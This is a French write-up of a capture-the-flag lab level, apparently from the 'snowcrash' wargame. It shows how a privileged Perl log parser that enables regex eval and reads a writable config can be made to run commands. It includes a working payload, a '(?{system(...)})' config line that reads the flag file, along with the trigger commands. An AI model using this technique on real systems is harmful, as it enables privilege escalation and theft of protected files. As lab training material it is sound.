# level06 — raven (Perl regex code execution)

## Cible
Un script Perl `raven.pl` (`/opt/snowcrash/level06/`) analyse des logs et
tourne avec les droits de flag06. Il charge sa config depuis
`/etc/raven/raven.conf`, écrivable par level06.

## Vulnérabilité
Le script active `use re 'eval';` (ligne 16), qui autorise l'exécution de code
Perl embarqué `(?{ ... })` dans une regex, **même** quand le motif vient d'une
variable. Or le motif `loglevel_pattern` est :
- surchargeable depuis la config (`load_config` écrase toute clé déjà connue, ligne 104) ;
- interpolé dans un match : `if ($line =~ /$pattern/)` (ligne 283), avec
  `$pattern = $CONFIG{loglevel_pattern}`.

En mettant un bloc `(?{ system(...) })` dans `loglevel_pattern`, la commande
s'exécute donc avec les droits de flag06 au moment où raven lit une ligne de log.
(Les autres motifs config `pid_pattern`/`hostname_pattern` sont dans des fonctions
jamais appelées → code mort, inutiles.)

## Découverte
    cat /opt/snowcrash/level06/raven.pl       # 'use re eval' + $line =~ /$pattern/
    ls -l /etc/raven/raven.conf               # conf ecrivable par level06

## Exploitation
Écrire dans `/etc/raven/raven.conf` un `loglevel_pattern` piégé, et monter les
seuils pour qu'un fichier de log soit bien traité (sinon le `=~` ne s'exécute
jamais) :

    log_dir          = /var/log/snowcrash
    retention_days   = 999999
    max_size         = 999999999999
    loglevel_pattern = (?{system("cat /home/flag06/.flag > /tmp/out")})

Puis déclencher raven et lire la sortie :

    ./raven
    cat /tmp/out

(La sortie de `system` va dans un fichier lisible par level06 ; `/home/flag06/.flag`
est lu car raven tourne en flag06.)

